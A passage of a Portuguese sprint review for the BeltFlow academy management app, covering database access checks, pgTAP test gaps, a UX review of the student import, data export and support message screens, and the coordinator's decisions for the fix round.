- **Duplicados:** `JOSÉ DA SILVA` e `  jose da   silva ` contra `José  da Silva` gravado → `duplicate`;
  arquivado conta; mesmo nome com outro nascimento → `create`; `D'Avila`/`D’Ávila` (apóstrofo curvo)
  → `duplicate` (o `unaccent` normaliza); NBSP no meio do nome também colapsa.
- **Regra do menor:** nascido há 18 anos menos 1 dia → `create_inactive_minor`; há 18 anos exatos →
  adulto; menor `experimental` sem responsável → inativo; parentesco sozinho → `import_guardian_invalid`.
- **Irmãos:** mesmo responsável (nome sem acento/maiúscula, telefone com ou sem máscara) → uma ficha só
  dentro do arquivo.
- **Contador de matrícula:** travado na gravação; erros e duplicados não gastam número; o contador
  termina no último número + 1; `create_student` concorrente espera a trava (sem ciclo de travas: a
  importação trava limite → contador; as outras funções travam só um dos dois).
- **Desempenho no pior caso:** 1.000 menores, cada um com responsável (aluno, evento, responsável,
  vínculo e as auditorias), numa academia com 5.000 alunos: prévia 0,34 s, gravação 1,2 s.
- **`export_academy_data`:** só o dono (admin, dono da B, plataforma, `null` → `forbidden`); a suspensa
  exporta; todas as FKs das tabelas exportadas são compostas com `academy_id` (conferido no catálogo:
  `classes`, `class_schedules`, `attendance`, `graduations`, `belt_levels`, `student_ranks`,
  `invoices`, `payments`, `certificates`, `leads`), e cada junção da função ainda filtra a academia:
  isolamento em duas camadas. Nenhuma coluna proibida (li as 11 subconsultas). Limite 3/h e registro
  conferidos pelos testes `43` (G1 a G5).
- **`consume_rate_limit`:** sem execute para `authenticated`/`anon`; upsert atômico (a segunda sessão
  espera a primeira e conta certo); chaves por academia ou pessoa, baldes separados pelo CHECK; o
  consumo vem depois do papel e do guarda em todas as seis funções; a limpeza apaga só janelas velhas
  da mesma chave (a tabela fica limitada a chaves x baldes).
- **Catálogo:** as 19 funções novas ou recriadas têm `search_path=""`; as oito de `private` não têm
  execute para a API; as oito públicas só para `authenticated`. As quatro tabelas novas e
  `action_rate_limits` têm RLS; `authenticated` só tem `SELECT` em `student_imports`, `data_exports` e
  `onboarding_dismissals`; `support_messages` sem nenhum grant (o dono da A recebe `permission denied`
  ao ler direto); `service_role` só `REFERENCES`/`TRIGGER`.
- **RLS direta:** o dono da B lê 0 linhas de `student_imports`, `data_exports` e
  `onboarding_dismissals` da A; o admin da A não lê `data_exports` nem a dispensa do dono.
- **Primeiros passos e mensagens:** dono da B, professor da A → `forbidden` em `academy_onboarding`,
  `dismiss_onboarding` e `send_support_message` na A; `platform_support_messages` e
  `set_support_message_status` → `forbidden` para o dono; a plataforma sem vínculo não manda mensagem
  pela academia; o admin não vê a mensagem do dono em `my_support_messages`; na suspensa o dono
  exporta e manda mensagem, mas convidar dá `academy_suspended`.
- **Convites recriados:** `diff` contra `20261230000200_academy_write_guard.sql` e
  `20261226000300_portal_review_fixes.sql`: só a linha do consumo (e `create or replace` no lugar de
  `drop/create`). No banco, só `create_invitation`, `create_portal_invitation` e `create_academy`
  (plataforma) criam token de convite: não há caminho que fuja do limite.

### Lacunas nos testes pgTAP

- **T1:** prévia = gravação com tab, NBSP e U+001C nas pontas do nome do aluno e do responsável (BD-M1).
- **T2:** ordem de trava da gravação (o contador ou o advisory lock antes de `v_seen`), presa no
  `prosrc` (BD-B1).
- **T3:** linhas que não são objeto (`"texto"`, `null`, array aninhado) e campos não texto (objeto,
  array, número no nome) (BD-B4).
- **T4:** responsável legal com parentesco `other`/`grandparent` (o comportamento escolhido, BD-B5); hoje
  só `mother`.
- **T5:** responsável já cadastrado na academia com o mesmo telefone (BD-B6).
- **T6:** fronteira dos 18 anos (18 anos menos 1 dia = menor; 18 exatos = adulto).
- **T7:** vínculo `removed` ou `suspended` (não a academia) recusado em `import_students`,
  `export_academy_data`, `send_support_message` e `dismiss_onboarding`.
- **T8:** recusas de papel na importação não consomem tentativa (o `43` confere isso na exportação, D7;
  o `42` só confere a suspensa, F3).
- **T9:** gravação que falha no fim não conta no limite: o teste deve prender o comportamento escolhido
  (hoje não conta; SEG-B4(b)).
- **T10:** tamanho máximo do corpo e dos campos (`import_too_large`, se BD-B3 for corrigido).
- **T11:** `page_path` com `//` e corpo só de quebras de linha (BD-B7).
- **T12:** desempenho da exportação perto do `statement_timeout` (o script `data_export.mjs` com
  ~300 mil presenças) (BD-B2).

## UX

Revisor independente de UX, 21/12/2026, na `feature/sprint-10a-pilot-ready` (commit `e8fccda`), contra
o app em produção local (`http://localhost:3000`) com o seed sintético. 152 capturas a 1440x900 e
375x812 em `docs/sprints/sprint-10/captures-10a/`, geradas por `capture-ux-10a.mjs` (fases `papeis`,
`importar`, `exportar`, `mensagem`, `plataforma`, `suspensa` e `erro`). Prefixos: `comeco-*` (Academia
Começo, só olhada), `meio-*` (academia nova com os passos pela metade), `import-*`, `export-*`,
`fale-*`, `plataforma-*`, `suspensa-*`, `demo-<papel>-*` e `erro-*`. Critérios: a skill
`beltflow-brand` (voz e marca), `docs/design/DESIGN_V2.md` e o contrato (seção 3).

### Dados sintéticos gravados nesta revisão
- **Academia nova** `meio-caminho-ux-mxws0ogd` ("Academia Meio Caminho UX mxws0ogd"), criada pela
  função `create_academy` da Super Admin, com o dono `ux10a-dono-mxws0ogd@beltflow.test` (senha do
  seed). Nela: 10 alunos importados (2 importações por tamanho de tela, nomes com "(fictício)"), a
  turma "Adulto noite (fictícia)" às terças 19:00, 3 exportações e uma 4ª recusada pelo limite, e 2
  mensagens no "Fale com a BeltFlow" (a sugestão foi marcada como vista e depois resolvida pela
  plataforma; a dúvida ficou "Nova").
- **Academia Suspensa:** 1 exportação e 1 mensagem ("Como faço para reativar a academia?").
- A Academia Começo e a Academia Demo só foram olhadas. Um `db:reset` volta ao seed.

### Resumo
| Critério | Resultado |
|---|---|
| Uma ação laranja por tela | OK: "Novo aluno" (início e alunos), "Importar N alunos" (prévia), "Baixar os dados" (exportar); nenhuma na folha, na plataforma → Mensagens nem no resultado |
| Alvos de 44 px | OK: nenhum alvo menor em `main` e `[role=dialog]` em todas as capturas medidas |
| Rolagem lateral em 375 px | OK: nenhuma (a fileira de filtros da prévia rola dentro dela, ver UX-B9) |
| Travessão como pontuação | OK nos textos da 10a. Só aparece no nome da turma do seed ("Adulto — Fundamentos"), que é dado |
| Papéis | OK: professor e financeiro sem "Importar planilha" e 404 em importar e exportar; admin importa e não vê "Exportar dados"; os quatro têm o "Fale com a BeltFlow"; primeiros passos só para dono e admin |
| Academia suspensa | OK: importar mostra o aviso no lugar do formulário; exportar e mandar mensagem funcionam |
| Botão inerte | Nenhum. Mas as etapas no topo da importação parecem botões e não são (UX-B1) |
| Prévia compreensível para o mestre | Não ainda (UX-A1, UX-A3, UX-M1, UX-M2) |
| Exportação diz o que vem e o que não vem | Sim, com clareza; falta retorno depois do clique (UX-M4) |
| Tela de erro com o código | Não foi possível provocar um erro de forma legítima (ver "Telas de erro") |

### Achados

#### UX-A1 (alta): cada "Conferir a planilha" esvazia o arquivo, e a etapa seguinte aparece fora da vista
- **Tela:** Importar planilha, etapas 1 e 2.
- **Captura:** `import-mobile-04-sem-ciencia.png` (o arquivo escolhido voltou a "nenhum arquivo"
  depois do aviso da ciência), `import-mobile-05-ligar-colunas.png` (no celular, depois de tocar
  "Conferir a planilha", a tela mostra a etapa 1 de novo, vazia, e "2. Ligar as colunas" só aparece no
  pé da tela), `import-desktop-05-ligar-colunas-inteira.png` e `import-desktop-06-previa-um-aluno.png`
  (a etapa 1 continua ativa acima, com o campo vazio e um segundo "Conferir a planilha").
- **Problema:** o formulário volta ao zero a cada envio (o arquivo some; a ciência às vezes fica
  marcada, às vezes não: `import-desktop-06` e `import-desktop-08-previa-inteira`). No celular, o
  mestre toca o botão e vê a mesma tela, agora vazia: parece que deu errado. Ele escolhe o arquivo de
  novo e envia de novo, ou desiste. Na etapa 2 há dois botões iguais "Conferir a planilha"; o de cima,
  com o campo vazio, não faz o que ele espera. Depois do aviso da ciência, é preciso escolher o arquivo
  outra vez.
- **Correção:** depois de ler o arquivo, recolher a etapa 1 num resumo de uma linha ("Planilha:
  alunos.csv, 10 linhas. Trocar a planilha") e mostrar só a etapa atual; levar a rolagem e o foco ao
  título da etapa nova (`scrollIntoView({ block: "start" })` e foco no `h2`). Quando o envio volta com
  erro (ciência, arquivo grande), manter o arquivo escolhido (o estado do cliente guarda o `File`).

#### UX-A2 (alta): a linha de exemplo do modelo vira aluno de verdade
- **Tela:** Importar planilha, "Baixar o modelo" e a prévia.
- **Captura:** `import-desktop-02-envio-inteira.png` (o botão "Baixar o modelo"); o modelo traz a linha
  "Aluno Exemplo da Silva", com responsável e e-mail (`src/lib/import/students.ts`, `TEMPLATE_EXAMPLE`).
- **Problema:** o mestre baixa o modelo, escreve os alunos embaixo do exemplo e envia. Nada reconhece a
  linha de exemplo: ela aparece como "Será criado" no meio de 100 linhas, e "Aluno Exemplo da Silva",
  10 anos, com a "Responsável Exemplo da Silva", entra na lista de alunos, no portal e nas
  mensalidades. É o erro mais provável do primeiro dia do piloto.
- **Correção:** pular a linha cujo nome é o do exemplo, com o motivo "Linha de exemplo do modelo
  (pulada)", ou entregar o modelo sem linha de dados e com o exemplo numa segunda aba ou num
  `LEIAME`. Teste: o modelo baixado e enviado sem mudar dá 0 alunos para criar.

#### UX-A3 (alta): a prévia não mostra faixa, grau, situação nem responsável
- **Tela:** Importar planilha, "3. Conferir e importar" e o resultado.
- **Captura:** `import-desktop-08-previa-inteira.png` (cada linha mostra só o nome e a data de
  nascimento), `import-desktop-12-lista-depois.png` ("Grau Demais PC": "Marrom, 9º grau" gravado; na
  prévia estava só "Será criado"), `import-desktop-06-previa-um-aluno.png` (a coluna "Graduação" foi
  ligada à faixa, e a prévia não deixa ver se deu certo).
- **Problema:** para o mestre, a faixa é o dado que importa. A prévia existe para ele conferir antes de
  gravar, e ela esconde justamente faixa, grau, situação e o responsável do menor. Uma coluna ligada
  errado na etapa 2 (ex.: "Graduação" no campo "Situação") só aparece depois de gravar. "Marrom, 9º
  grau" passa sem aviso (o banco aceita de 0 a 10 para qualquer faixa, igual ao cadastro).
- **Correção:** em cada linha da prévia, abaixo do nome: o desenho da faixa com o texto (`BeltChip`,
  "Marrom, 9º grau"), a situação em pílula e, para menor, "Responsável: Carla Lopes (mãe)". No
  computador, uma tabela com essas colunas. Um aviso amarelo (sem bloquear) quando o grau passa do
  máximo da faixa na regra da academia: "Marrom vai até o 4º grau na sua regra. Confira."

#### UX-M1 (média): repetido na própria planilha aparece como "Já existe"
- **Tela:** prévia e resultado.
- **Captura:** `import-desktop-08-previa-inteira.png` (linha 8, "Rafael Teixeira", igual à linha 1:
  "Já existe (pulado)"), `import-desktop-11-resultado.png` (a mesma linha: "Já existia (pulado)", logo
  abaixo da linha 1 "Criado").
- **Problema:** o mestre lê que o Rafael "já existia", mas ele nunca foi cadastrado. O resumo soma os
  dois casos ("2 já existem"). Ele não sabe se tem aluno em dobro nem onde.
- **Correção:** um rótulo próprio para a repetição no arquivo: "Repetido na planilha (igual à linha 2)";
  e "Já cadastrado (pulado)" para quem já está na academia. No resumo: "1 já cadastrado e 1 repetido
  na planilha".

#### UX-M2 (média): "Linha 1" não é a linha 1 do Excel
- **Tela:** prévia, resultado e o CSV do resultado.
- **Captura:** `import-desktop-08-previa-inteira.png` ("Linha 1" é o primeiro aluno; no Excel ele está
  na linha 2, porque a 1 é o cabeçalho).
- **Problema:** o aviso pede "corrija a planilha e envie de novo". O mestre abre o Excel na linha 4 para
  corrigir a data e encontra outro aluno.
- **Correção:** numerar como o Excel (a primeira linha de dados é a 2) e escrever "Linha 2 da
  planilha" na primeira vez, ou "Linha 2" com a dica "a linha 1 é o cabeçalho" perto do resumo.

#### UX-M3 (média): o resultado aparece com o título fora da tela
- **Tela:** resultado da importação.
- **Captura:** `import-desktop-11-resultado.png` e `import-mobile-11-resultado.png` (a tela fica no meio
  da lista "Linha por linha"; "4 alunos importados" e "Ver os alunos" ficaram acima).
- **Problema:** o `focus()` na região inteira (mais alta que a tela) não rola até o começo dela. O
  mestre vê linhas "Criado" e "Não importado (erro)", sem o resumo nem o caminho para os alunos.
- **Correção:** `ref.current.scrollIntoView({ block: "start" })` e foco no título do cartão (ou na
  própria região com `preventScroll` depois da rolagem). O mesmo para a prévia (UX-A1).

#### UX-M4 (média): "Baixar os dados" não dá retorno
- **Tela:** Configurações → Exportar dados.
- **Captura:** `export-desktop-03-logo-depois-sem-recarregar.png` (o arquivo já baixou e a tela ainda diz
  "Os dados ainda não foram exportados."), `export-desktop-04-depois-recarregada.png` (só depois de
  recarregar: "Última exportação em 21/12/2026 às 01:31, por Mestre Paulo").
- **Problema:** o botão não muda enquanto o arquivo é gerado (com muitos alunos leva segundos) e nada
  muda depois. O dono toca de novo e gasta as 3 exportações da hora (`export-mobile-05-limite.png`).
- **Correção:** estado "Gerando o arquivo…" no botão (com `aria-busy`) até o download começar, e depois
  um aviso "Arquivo baixado. Confira a pasta Downloads." com a última exportação atualizada (ex.:
  baixar por `fetch` no cliente e `router.refresh()`, ou um cookie de conclusão).

#### UX-M5 (média): o arquivo exportado fala a língua do sistema, não a do mestre
- **Tela:** Exportar dados, "O que vem no arquivo".
- **Captura:** `export-desktop-02-antes.png` ("Datas no formato AAAA-MM-DD e valores em centavos",
  "Mensalidades dos alunos (valores em centavos)", "Interessados do CRM").
- **Problema:** o dono abre `mensalidades.csv` no Excel e vê 15000 onde a mensalidade é R$ 150,00, e
  datas ao contrário. A tela avisa, mas a explicação já é sinal de que o arquivo não serve bem a quem
  vai usar. "CRM" é jargão (a tela do app se chama "Interessados").
- **Correção:** manter as colunas técnicas (servem para levar a outro sistema) e somar ao lado
  "Valor (R$)" com "150,00" e "Data" em dd/mm/aaaa; na tela: "Valores em reais e datas em dd/mm/aaaa,
  prontos para abrir no Excel ou no Google Planilhas." Trocar "Interessados do CRM e a etapa de cada
  um" por "Interessados e a etapa de cada um". Se a decisão for manter só centavos, levar ao fundador.

#### UX-M6 (média): no celular, "Baixar os dados" fica depois de duas telas de lista
- **Tela:** Exportar dados em 375 px.
- **Captura:** `export-mobile-02-antes-inteira.png` e `export-mobile-05-limite.png` (o cartão "Baixar"
  vem depois dos 11 arquivos e do "O que não vem").
- **Problema:** a ação da tela fica no fim; o aviso de dados pessoais e a última exportação também.
- **Correção:** no celular, o cartão "Baixar" primeiro (ordem `order-first` abaixo de `xl`), com a
  lista logo depois; ou a lista dos arquivos recolhida em "Ver os 11 arquivos".

#### UX-M7 (média): o "Fale com a BeltFlow" não tem caminho de resposta
- **Tela:** folha "Fale com a BeltFlow" e Plataforma → Mensagens.
- **Captura:** `fale-desktop-04-enviada.png` (uma "Dúvida" enviada, com a situação "Nova"),
  `plataforma-desktop-03-mensagens-inteira.png` (a equipe vê academia, nome e página, sem e-mail ou
  telefone de quem mandou, e só pode marcar "Vista" ou "Resolvida").
- **Problema:** a pessoa faz uma pergunta e a única resposta possível é a pílula mudar para
  "Resolvida", sem a resposta. A equipe BeltFlow precisa procurar o contato em outro lugar. Para quem
  mandou, "Nova" é a palavra de quem recebe.
- **Correção:** decisão do fundador para o piloto. Mínimo: na plataforma, o e-mail de quem mandou (com
  "Responder por e-mail", `mailto:`); na folha, a frase "A equipe BeltFlow responde no seu e-mail em
  até 1 dia útil." Para quem mandou, os rótulos "Enviada", "Lida pela BeltFlow" e "Resolvida". Depois
  do piloto, uma resposta escrita na própria mensagem.

#### UX-M8 (média): dois roteiros de primeiros passos no mesmo início
- **Tela:** Visão geral da Academia Começo.
- **Captura:** `comeco-dono-mobile-01-inicio-inteira.png` (no topo, "Primeiros passos" com "Convidar
  alguém para a equipe"; no pé, o cartão antigo "Próximo passo: convide sua equipe" com "Convidar").
- **Problema:** o mesmo passo aparece duas vezes, com nomes e botões diferentes; o mestre não sabe qual
  lista seguir.
- **Correção:** esconder o cartão "Próximo passo" enquanto o "Primeiros passos" estiver à vista.

#### UX-B1 (baixa): as etapas do topo parecem botões
- **Captura:** `import-desktop-02-envio-inteira.png`. As etapas são pílulas com contorno, iguais aos
  filtros "Todas 10" e "Com erro 4" logo abaixo, mas não respondem ao toque.
- **Correção:** sem contorno nas etapas futuras (só o número e o texto em cinza) e um traço entre elas,
  ou "Etapa 1 de 3: Enviar a planilha" em texto.

#### UX-B2 (baixa): o campo do arquivo é o do navegador
- **Captura:** `import-desktop-02-envio-inteira.png` (o botão e o texto do navegador; nesta captura,
  em inglês: "Choose File", "No file chosen", porque o Chromium de teste está em inglês).
- **Correção:** uma área própria "Escolher a planilha" (pílula de 44 px) com o nome do arquivo escolhido
  e o tamanho. E uma linha para quem tem `.xlsx`: "Sua planilha é do Excel (.xlsx)? Abra no Excel e use
  Arquivo, Salvar como, CSV (separado por ponto e vírgula)."

#### UX-B3 (baixa): erros um de cada vez e textos que não dizem o que falta
- **Captura:** `import-desktop-03-sem-arquivo.png` (sem arquivo e sem ciência, só aparece o aviso da
  ciência; o do arquivo só vem no envio seguinte), `import-desktop-08-previa-inteira.png` (linha 10,
  sem data: "Data de nascimento inválida. Use o formato dd/mm/aaaa, de 1900 em diante.").
- **Correção:** mostrar os dois avisos juntos ("Escolha o arquivo da planilha." e o da ciência). Para a
  data vazia: "Falta a data de nascimento."

#### UX-B4 (baixa): estados vazios ainda não falam da planilha
- **Captura:** `import-desktop-01-alunos-vazio.png` e `suspensa-dono-desktop-02-alunos.png`.
- **Problema:** "Cadastre o primeiro aluno para começar." não lembra a importação, que é o jeito mais
  rápido de começar; na academia suspensa, a frase convida a cadastrar o que não pode ser cadastrado.
- **Correção:** "Cadastre o primeiro aluno ou importe a planilha que você já usa." e, na suspensa,
  "Nenhum aluno cadastrado." sem o convite.

#### UX-B5 (baixa): o "Fale com a BeltFlow" fica escondido no pé do menu
- **Captura:** `demo-professor-mobile-02-menu.png` (no celular, abaixo da dobra do menu),
  `fale-desktop-01-vazia.png` (no computador, no rodapé da barra, perto de "Sair"; a 900 px a barra
  precisa rolar para ele aparecer em quem tem o menu inteiro).
- **Correção:** manter no rodapé, mas dar um atalho onde a pessoa precisa: no aviso da academia suspensa
  ("Fale com a equipe BeltFlow" vira o botão que abre a folha), no aviso de importação recusada
  (`suspensa-dono-desktop-03-importar.png`) e na tela de erro ("Mandar o código para a BeltFlow", com o
  código já no texto).

#### UX-B6 (baixa): o tipo já vem marcado como "Sugestão"
- **Captura:** `fale-mobile-01-vazia.png`. Quem tem um problema e não mexe no tipo manda uma
  "Sugestão", e a plataforma filtra errado.
- **Correção:** nenhum tipo marcado, com o aviso "Escolha o tipo." no envio; ou "Dúvida" como padrão,
  que é o caso mais comum no começo.

#### UX-B7 (baixa): Plataforma → Mensagens
- `plataforma-desktop-03-mensagens-inteira.png`: as pílulas têm "Novas", "Vistas" e "Resolvidas", mas
  não "Todas"; depois de escolher uma, a volta é pelo "Limpar filtros" ou pela URL. Pôr "Todas 7" na
  frente.
- `plataforma-mobile-03-mensagens.png`: seis campos de filtro antes da primeira mensagem (o mesmo do
  UX-B4 da 09a). No celular, recolher os filtros em "Filtrar mensagens".
- A mensagem da academia suspensa (`suspensa-dono-desktop-07-fale-conosco-enviada.png`) chega sem
  mostrar a situação da academia; uma pílula "Suspensa" ao lado do nome ajuda a responder.
- "Marcar como vista" e "Marcar como resolvida" não dão aviso; a mudança da pílula basta, mas um
  `aria-live` ("Mensagem marcada como vista.") ajuda o leitor de tela.

#### UX-B8 (baixa): limite de exportação sem hora para tentar de novo
- **Captura:** `export-mobile-05-limite.png` ("Muitas exportações em pouco tempo (até 3 por hora).
  Espere um pouco e tente de novo.").
- **Correção:** "Você já baixou 3 vezes na última hora. Tente de novo depois das 02:31." O aviso também
  fica na URL (`?erro=rate_limited`) e volta ao recarregar; limpar o parâmetro depois de mostrar.

#### UX-B9 (baixa): detalhes
- A fileira de filtros da prévia rola de lado no celular sem sinal de que há mais
  (`import-mobile-08-previa.png`, "Serão cria" cortado): quebrar em duas linhas ou um degradê no fim.
- O passo "Preencher os dados da academia: Telefone, cidade e fuso horário." pede o que o formulário
  chama de "(opcional)" (`meio-dono-desktop-02-inicio-metade.png` com `export-desktop-01-configuracoes.png`):
  "Telefone e cidade, para os alunos acharem a academia."
- No resultado, a etapa 1 continua inteira acima do cartão "1 aluno importado"
  (`import-desktop-07-resultado-um-aluno.png`); com o UX-A1, ela vira o resumo de uma linha.

### Telas de erro
Não foi possível provocar um erro de servidor de forma legítima: os endereços malformados testados
(aluno e turma com identificador inválido, mês e data impossíveis, filtros estranhos) dão "Página não
encontrada" ou a própria página com o filtro ignorado (`erro-*` e o resumo do script). Pela leitura do
código, `src/app/app/[academySlug]/error.tsx` mostra o Beltinho triste, "Não foi possível carregar esta
página", "Tentar de novo" e "Voltar ao início", e o `ErrorCode` com "Código do erro: <digest>" em texto
pequeno e selecionável e "Se o problema continuar, mande este código pelo Fale com a BeltFlow, no
menu." O texto é bom. Sugestão (UX-B5): um botão que abre a folha com o código já escrito. Observação
técnica: as páginas "não encontrada" dentro da academia responderam HTTP 200 (`erro-*-08-200.png` e o
resumo do script), não 404; não muda nada para a pessoa, mas vale a revisão de código.

### Conferido e bom
- **Primeiros passos** (`comeco-dono-desktop-01-inicio.png`, `meio-dono-desktop-02-inicio-metade.png`):
  os seis passos com link, marcados pelo dado real ("Feito." em verde), contador "2 de 6" e barra de
  progresso, "Não mostrar mais" discreto. Some para a Demo (tudo feito) e para professor e financeiro.
- **Ligar as colunas** (`import-desktop-05-ligar-colunas-inteira.png`): reconhece "Aluno", "Celular" e
  "Graduação" sozinho, mostra um exemplo da coluna em cada opção e diz qual campo obrigatório faltou.
- **Resumo da prévia** em português claro ("3 serão criados, 1 menor entra como inativo, 2 já existem e
  4 com erro. Nada foi gravado ainda."), filtros por tipo com contagem, motivo do erro perto da linha,
  o botão laranja com o número certo ("Importar 4 alunos") e o aviso de que as linhas com erro não
  entram e quem já entrou será pulado.
- **Resultado** com o Beltinho de vitória, "Ver os alunos", "Baixar o resultado" (CSV) e "Importar outra
  planilha"; menor sem responsável entra como "Inativo" na lista.
- **Exportar dados**: "O que vem" com o nome de cada arquivo e "O que não vem" lado a lado, o aviso de
  dados pessoais, a última exportação com data e autor, e a página na academia suspensa.
- **Fale com a BeltFlow**: folha com título, descrição, pílulas de tipo com `radio`, o aviso "Não escreva
  dados de alunos aqui" antes do campo, contador de caracteres, erro do campo em português, "Mensagem
  enviada" e "Suas mensagens" com a situação; ocupa a tela toda no celular e funciona na suspensa.
- **Plataforma → Mensagens**: contagem de novas no menu, pílulas por situação, filtros com "Limpar
  filtros", estado vazio com filtro ("Nenhuma mensagem com esses filtros."), data da vista e da
  resolução, "Reabrir como vista".
- **Academia suspensa**: "Importar planilha" some da lista de alunos e a página explica "A importação
  volta a funcionar quando a academia for reativada" (sem formulário para preencher à toa, o que a 09a
  pediu no UX-A2 dela).
- **Coerência com a 09a**: mesmas folhas, pílulas, avisos de erro e sucesso, a faixa de aviso com "Como
  pagar"; nenhuma ação laranja a mais.

## Decisões do coordenador para a rodada de correções
Corrigidos antes desta rodada, pelo coordenador (commit `e8fccda`): **SEG-M1** (leitor recusa mais de 100 colunas antes de alinhar as linhas), **SEG-M2** (células com vírgula ou tab entre aspas), **SEG-B5** (modo de relatório da CSP ignorado na produção da Vercel; falta só o `docs/SECURITY.md`), **SEG-B6** (caminho do backup entre aspas no Windows).

### FIX-BANCO (migration nova `20261231000200_pilot_review_fixes.sql`, testes e espelho)
| Achado | Decisão |
|---|---|
| BD-M1 | Normalizar antes de aparar: todo espaço Unicode e caractere de controle vira espaço, junta, depois apara; o mesmo para o responsável. Prévia e gravação iguais; nenhum CHECK cru chega ao app (T1) |
| SEG-B1 / BD-B1 | Trava explícita por academia na gravação (`pg_advisory_xact_lock`) antes de ler quem já existe; teste que prende a ordem (T2) |
| BD-B3 / T10 | Teto do corpo: `p_rows` acima de 2 MB → `import_too_large`; campo acima do tamanho do contrato vira erro da linha antes de qualquer trabalho pesado |
| BD-B4 / T3 | Tipos estritos: linha que não é objeto e campo que não é texto viram `error` da linha; telefone com letra → `import_phone_invalid` (não apagar em silêncio); a versão da ciência segue a regra do cadastro manual (não vazia, até 40) |
| SEG-B2 / BD-B5 / T4 | **Só "mãe", "pai" e "responsável legal" contam como responsável legal.** "Avô/avó" e "Outro" são vinculados sem a marca de legal, e o menor entra inativo (`create_inactive_minor`), como na regra D-S2-4. A prévia explica o motivo |
| BD-B6 / T5 | Responsável que já existe na academia com o mesmo e-mail (sem maiúsculas) é reaproveitado, não duplicado; sem e-mail, cria um novo |
| UX-M1 | Linha repetida dentro do arquivo continua `duplicate`, mas com `error_key = 'import_duplicate_in_file'`; repetida no banco, `import_duplicate_existing` |
| BD-B7 / T11 | `page_path` precisa começar com `/` seguido de algo que não seja `/`; corpo precisa ter algum caractere visível |
| BD-B2 / T12 | **Aceito para o piloto** (a academia do piloto fica bem abaixo de 350 mil presenças). O tempo esgotado (57014) vira a chave `export_too_large` traduzida no app; o risco e o caminho (exportar por partes) ficam no relatório e no `docs/OPERATIONS.md` |
| SEG-B4 | Aceito: janela fixa, documentado |
| T6, T7, T8, T9 | Testes novos |
| UX-M7 | A plataforma passa a ver o **e-mail de acesso** de quem mandou a mensagem, para responder fora do app; a folha diz "A equipe BeltFlow responde pelo seu e-mail de acesso". **Decisão tomada sem o fundador: confirmar** |

### FIX-TELAS (app e telas)
| Achado | Decisão |
|---|---|
| UX-A1 | Depois de conferir, a etapa 1 recolhe num resumo ("Planilha: alunos.csv · trocar arquivo") e a tela rola até a prévia; o arquivo não some sem explicação |
| UX-A2 | A linha de exemplo do modelo é reconhecida (todos os campos iguais aos do modelo) e ignorada, com o aviso "A linha de exemplo do modelo foi ignorada" |
| UX-A3 | A prévia mostra faixa e grau, situação e responsável (nome e parentesco) de cada linha; grau acima do que a faixa permite fica com aviso, se a regra existir no app (senão, só mostrar) |
| UX-M1 | "Repetido na planilha" separado de "Já cadastrado" |
| UX-M2 | "Linha N" com o número da linha no Excel (cabeçalho é a 1) |
| UX-M3, UX-B9 | Resultado no topo, com foco e rolagem; etapas anteriores recolhidas |
| UX-M4, UX-B8 | Botão com estado "Gerando o arquivo..." e bloqueado até o download começar; depois, a página mostra a última exportação sem recarregar; o aviso de limite diz a partir de quando dá para tentar de novo e some depois de ler |
| UX-M5 | No CSV: valores em reais (`150,00`, coluna "Valor (R$)"), datas `dd/mm/aaaa`, "interessados" no lugar de "CRM"; o `LEIAME.txt` explica |
| UX-M6 | No celular, o cartão "Baixar os dados" vem antes das listas |
| UX-M7 | Texto da folha e o e-mail na tela da plataforma |
| UX-M8 | Com "Primeiros passos" visível, o cartão antigo "Próximo passo: convide sua equipe" não aparece |
| UX-B1 a B7 | Corrigir como a revisão sugere: etapas sem cara de botão; orientação para `.xlsx` ("No Excel: Arquivo, Salvar como, CSV"); todos os erros da linha de uma vez e "Falta a data de nascimento"; lista vazia fala da planilha e não convida na suspensa; avisos da suspensa e da tela de erro abrem a folha; tipo da mensagem sem marcação prévia; pílula "Todas", filtros recolhidos no celular e a situação da academia na lista da plataforma |
| Nota da UX | Páginas "não encontrada" devolvendo HTTP 200: conferir e corrigir se for nosso (`notFound()` dentro de layout com streaming) |
| SEG-B3 | Aceito e documentado: o limite de corpo é global no Next; as ações de login e cadastro já têm teto próprio nos esquemas |
